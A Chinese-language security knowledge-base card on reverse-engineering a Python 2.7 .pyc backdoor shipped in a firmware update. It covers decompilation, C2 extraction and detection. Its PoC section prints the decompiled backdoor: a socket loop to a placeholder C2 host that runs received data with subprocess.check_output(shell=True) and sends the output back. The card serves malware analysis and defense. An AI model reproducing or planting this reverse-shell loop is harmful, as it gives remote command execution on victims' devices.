---
id: code-analysis-reverse-firmware-pyc-backdoor-socket-subprocess-c2
title: 固件更新包中的 .pyc 后门：反编译 Python 2.7 字节码还原 socket 回连循环与 subprocess.check_output(shell=True) 远程命令执行，提取硬编码 C2
type: scenario
domain: code-analysis
path: code-analysis/reverse/firmware
technique: firmware-pyc-backdoor-decompile-c2-extraction
tags:
- iot
- firmware
- reverse
- pyc
- python
- backdoor
- c2
- rce
- malware-analysis
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1152
  verified_at: '2026-12-13T12:07:16+08:00'
  notes: 已对照原文与全部截图核对：update/tmp 下 ce.pyc 与 runs.py、反编译结果为 Python 2.7、socket.gethostbyname 加 socket.connect 硬编码域名端口、recv(1024)、subprocess.check_output(shell=True) 执行并 send 回显的循环均与反编译截图一致；卡片未写入flag值。
url: /docs/code-analysis/reverse/firmware/code-analysis-reverse-firmware-pyc-backdoor-socket-subprocess-c2/
draft: false
kb_aliases:
- 固件 pyc 后门
- pyc 反编译找 C2
- Python 后门固件分析
- subprocess.check_output shell 后门
- socket 回连脚本后门
- ce.pyc
- runs.py 固件更新
---

## 一句话结论

固件/更新包解包后若看到 `.pyc`（本例更新目录 `update/tmp/` 下的 `ce.pyc`，旁边还有 `runs.py`），先按字节码版本反编译而不是直接运行：本例还原出 Python 2.7 脚本后门——`get_ip_address` 解析硬编码域名，`socket.connect((域名, 端口))` 建链后循环 `recv(1024)`，把收到的每条数据交给 `subprocess.check_output(data, shell=True)` 执行并 `send` 回显，直到连接断开——即一条随固件更新的远程命令执行后门，硬编码的域名/端口就是 C2 IOC。

## 原理

- **`.pyc` 是可直接反编译的字节码**：Python 源码编译后的 code object 保留常量表与全部指令，`uncompyle6`/`decompyle3` 或在线反编译器可按版本还原出接近源码的逻辑；即使不反编译，用 `pycdas`/`strings` 也能先捞出常量表里的域名、端口与 `shell=True` 这类关键字符串。
- **版本必须匹配**：`.pyc` 头部魔数标识 Python 版本（本例反编译结果为 Python 2.7），用错版本的反编译器会失败或产出乱码；先看魔数/文件头再选工具。
- **脚本后门的运行时条件**：设备固件自带 Python 运行时，并且更新流程（同目录 `runs.py` 之类入口）会执行该脚本；因此攻击者只需替换/新增更新包中的 `.pyc` 即可在设备上持久化命令执行，不需要编译 native 二进制。
- **RCE 成立的原因**：网络输入未经任何过滤直接进入 `subprocess.check_output(..., shell=True)`——不仅执行任意命令，还经过 shell 解释，管道、重定向、命令拼接全部可用；回显通过同一 socket 回传，构成完整的交互式后门。
- **取证价值**：反编译结果同时给出 C2 域名/端口、连接协议（裸 TCP、长度 1024 的 recv）、执行方式（shell=True）与入口文件关系，可直接产出 IOC 与检测规则。

## 触发条件

- 拿到固件镜像、OTA 更新包或设备文件系统（binwalk/解包后可见文件树），其中存在 `.pyc`/`.py` 更新脚本。
- 设备或固件包含 Python 运行时，且启动/更新流程会调用该脚本。
- 分析环境无需运行样本：反编译与常量提取即可完成判定；若需动态验证，应在隔离环境并屏蔽外联。

## 利用步骤

1. 解包固件/更新包：`binwalk -e`、`unsquashfs`、直接解压 zip/tar 或挂载镜像，重点看 `update/`、`tmp/`、`/usr/lib/python*` 等目录。
2. 定位可疑脚本：本例 `update/tmp/ce.pyc`（同目录 `runs.py` 作为入口/调度）；记录文件大小、时间与所在更新流程。
3. 判断 Python 版本：读 `.pyc` 头部魔数（或 `file`/十六进制查看），选择匹配的反编译器（Python 2.7 用 uncompyle6/decompyle3 的对应版本，或在线反编译服务）。
4. 反编译并审计关键逻辑：`socket` 连接目标（硬编码域名/端口）、`recv` 循环、`subprocess`/`os.system` 调用、`shell=True`、回显发送；同时检查 `runs.py` 如何调用该脚本及是否注册自启动。
5. 提取 IOC：C2 域名、端口、协议特征（如固定 1024 字节 recv）、文件路径与哈希；与流量/主机侧日志比对是否存在外联。
6. 交叉验证：用 `strings`/`pycdas` 在字节码常量中核对域名与端口，避免反编译误差；不要在分析机上运行该 pyc。

## PoC

反编译结果的结构化还原（按原文反编译代码整理，未运行）：

```python
# Python 2.7 后门逻辑（结构示意）
class Run:
    def get_ip_address(self, hostname):
        return socket.gethostbyname(hostname)      # 解析硬编码域名

    def execs(self):
        IP = str(self.get_ip_address("<硬编码域名>"))
        PORT = <硬编码端口>
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((IP, PORT))
        while True:
            data = sock.recv(1024)
            if data:
                response = subprocess.check_output(data, shell=True)  # 任意命令执行
                sock.send(response)
                continue
            sock.close()
            break
```

```text
IOC 提取点：<硬编码域名>、<硬编码端口>、recv 长度 1024、shell=True、update/tmp/ce.pyc 与 runs.py 的调用关系
```

## 变体与关联

- **脚本形态变体**：`.py` 源码、`.pyc` 字节码、PyInstaller 打包的可执行体；PyInstaller 场景需先从 CArchive/pyz 中提取再反编译，见 [[code-analysis-reverse-unpacking-pyinstaller-carchive-pyz-extract]]。
- **pyc 伪装与破坏**：把 pyc 改名/伪装成其他扩展名或修改魔数规避识别，见 [[code-analysis-reverse-unpacking-pyc-disguised-as-py-magic-version-triage]]；字节码插入垃圾数据时需先清理，见 [[code-analysis-reverse-unpacking-pyc-bytecode-junk-remove-co-code-length]]；只提取常量（域名/密钥）可用 [[code-analysis-reverse-unpacking-pycdas-constants-key-disassembly]]。
- **固件 native 后门**：非脚本后门（UPX 壳、C2 提取）见 [[code-analysis-reverse-firmware-backdoor-binary-upx-c2-extraction]]，与本卡互补——前者针对二进制，本卡针对随更新包投放的 Python 脚本后门。
- **入口与持久化**：关注 `runs.py`/更新脚本的调用链与开机自启，判断后门是否在每次启动或每次升级时执行。
- **边界**：反编译结果依赖字节码版本与工具；被强混淆（改名、加密字符串、eval 拼接）的 pyc 需要动态/常量还原辅助。若设备运行时被裁剪（无 Python），脚本后门无法执行，但仍可作为供应链投递证据。

## 检测与防御

- **固件侧**：对固件/OTA 包做 SBOM 与文件类型清单，出现 `.pyc`/`.py` 更新脚本即人工审计；扫描常量表中的域名、IP、`subprocess`、`os.system`、`shell=True`、`socket` 组合。
- **更新链**：OTA 包签名校验与回滚保护；禁止未签名脚本进入更新目录；更新流程只允许白名单脚本执行。
- **运行时**：设备出网白名单与 DNS 日志监控（硬编码域名解析、非常规端口外联）；裁剪 Python 运行时、以最小权限运行更新脚本、禁用 shell。
- **响应**：以反编译出的域名/端口做流量排查与封禁，提取 `ce.pyc`/`runs.py` 哈希做全网扫描，检查同批固件是否被同源投递；保留更新包原始哈希作为证据。
